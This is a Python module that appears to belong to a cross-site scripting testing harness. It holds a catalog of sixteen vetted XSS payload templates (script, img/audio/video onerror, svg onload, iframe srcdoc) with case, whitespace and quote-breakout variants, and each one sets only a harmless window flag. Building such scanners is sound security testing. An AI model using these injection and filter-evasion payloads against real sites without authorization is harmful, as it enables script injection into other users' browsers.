"""Small, reviewed execution-signal templates adapted from operator examples.

The source list contains many spellings of the same browser behavior, including
manual-interaction and network-delivery payloads.  This catalog only produces
automatic, same-page signals.  It does not by itself prove that a target
executed a payload; the HTTP and browser evidence chain remains mandatory.
"""

from __future__ import annotations

import re
from dataclasses import dataclass, field

MAX_EXPANDED_PROBES = 16
_SIGNAL = "__HARNESS_SIGNAL__"
_PROBE_ID = re.compile(r"__xss_probe_[A-Za-z0-9_]{12,48}\Z")
_CONTEXTS = frozenset({"html_text", "quoted_attr", "dom_query", "dom_fragment"})
_HTML_CONTEXTS = frozenset({"html_text", "quoted_attr"})
_ALL_CONTEXTS = _CONTEXTS


@dataclass(frozen=True, slots=True)
class VettedTemplate:
    """One bounded, automatic payload family with an exact probe signal."""

    template_id: str
    contexts: frozenset[str]
    tag: str
    markup: str = field(repr=False)
    trigger: str = "automatic"

    def __post_init__(self) -> None:
        if (
            re.fullmatch(r"[a-z][a-z0-9_]{2,79}", self.template_id) is None
            or not self.contexts
            or not self.contexts <= _CONTEXTS
            or self.tag not in {"script", "img", "svg", "audio", "video", "iframe"}
            or self.markup.count(_SIGNAL) != 1
            or self.trigger != "automatic"
        ):
            raise ValueError("invalid XSS execution template")

    def render(self, probe_id: str, quote: str = "") -> str:
        """Create a unique, inert execution signal for one input candidate.

        `quote` is the measured enclosing attribute quote when escaping a
        quoted attribute; no guessed quote or external URL is introduced here.
        """
        if not isinstance(probe_id, str) or _PROBE_ID.fullmatch(probe_id) is None:
            raise ValueError("invalid unique probe ID")
        if quote not in {"", "'", '"'} or (quote and "quoted_attr" not in self.contexts):
            raise ValueError("unsupported attribute breakout quote")
        prefix = quote + ">" if quote else ""
        return prefix + self.markup.replace(_SIGNAL, f"window.{probe_id}=1")


# The order goes from ordinary syntax to distinct parser/event families.  Every
# src is a local data URL; no template sends a request or reads a secret.
_CATALOG: tuple[VettedTemplate, ...] = (
    VettedTemplate(
        "script_plain_v1",
        _HTML_CONTEXTS,
        "script",
        "<script>__HARNESS_SIGNAL__</script>",
    ),
    VettedTemplate(
        "img_data_onerror_v1",
        _ALL_CONTEXTS,
        "img",
        '<img src="data:image/png;base64,AA" onerror="__HARNESS_SIGNAL__">',
    ),
    VettedTemplate(
        "svg_onload_v1",
        _HTML_CONTEXTS,
        "svg",
        '<svg onload="__HARNESS_SIGNAL__"></svg>',
    ),
    VettedTemplate(
        "script_type_v1",
        _HTML_CONTEXTS,
        "script",
        '<script type="text/javascript">__HARNESS_SIGNAL__</script>',
    ),
    VettedTemplate(
        "script_tab_v1",
        _HTML_CONTEXTS,
        "script",
        "<script\t>__HARNESS_SIGNAL__</script>",
    ),
    VettedTemplate(
        "script_newline_v1",
        _HTML_CONTEXTS,
        "script",
        "<script\n>__HARNESS_SIGNAL__</script>",
    ),
    VettedTemplate(
        "script_formfeed_v1",
        _HTML_CONTEXTS,
        "script",
        "<script\f>__HARNESS_SIGNAL__</script>",
    ),
    VettedTemplate(
        "script_mixed_case_v1",
        _HTML_CONTEXTS,
        "script",
        "<ScRiPt>__HARNESS_SIGNAL__</ScRiPt>",
    ),
    VettedTemplate(
        "img_mixed_case_v1",
        _ALL_CONTEXTS,
        "img",
        '<IMG SRC="data:image/png;base64,AA" OnErRoR="__HARNESS_SIGNAL__">',
    ),
    VettedTemplate(
        "img_single_quote_v1",
        _ALL_CONTEXTS,
        "img",
        "<img src='data:image/png;base64,AA' onerror='__HARNESS_SIGNAL__'>",
    ),
    VettedTemplate(
        "img_unquoted_handler_v1",
        _ALL_CONTEXTS,
        "img",
        '<img src="data:image/png;base64,AA" onerror=__HARNESS_SIGNAL__>',
    ),
    VettedTemplate(
        "svg_mixed_case_v1",
        _HTML_CONTEXTS,
        "svg",
        '<SVG OnLoAd="__HARNESS_SIGNAL__"></SVG>',
    ),
    VettedTemplate(
        "svg_unquoted_handler_v1",
        _HTML_CONTEXTS,
        "svg",
        "<svg onload=__HARNESS_SIGNAL__></svg>",
    ),
    VettedTemplate(
        "audio_data_onerror_v1",
        _ALL_CONTEXTS,
        "audio",
        '<audio src="data:audio/wav;base64,AA" onerror="__HARNESS_SIGNAL__"></audio>',
    ),
    VettedTemplate(
        "video_data_onerror_v1",
        _ALL_CONTEXTS,
        "video",
        '<video src="data:video/mp4;base64,AA" onerror="__HARNESS_SIGNAL__"></video>',
    ),
    VettedTemplate(
        "iframe_srcdoc_onload_v1",
        _ALL_CONTEXTS,
        "iframe",
        '<iframe srcdoc="" onload="__HARNESS_SIGNAL__"></iframe>',
    ),
)


def candidate_templates(context: str) -> tuple[VettedTemplate, ...]:
    """Return only the reviewed automatic families for one observed context."""
    if context not in _CONTEXTS:
        raise ValueError("unsupported XSS reflection context")
    return tuple(item for item in _CATALOG if context in item.contexts)
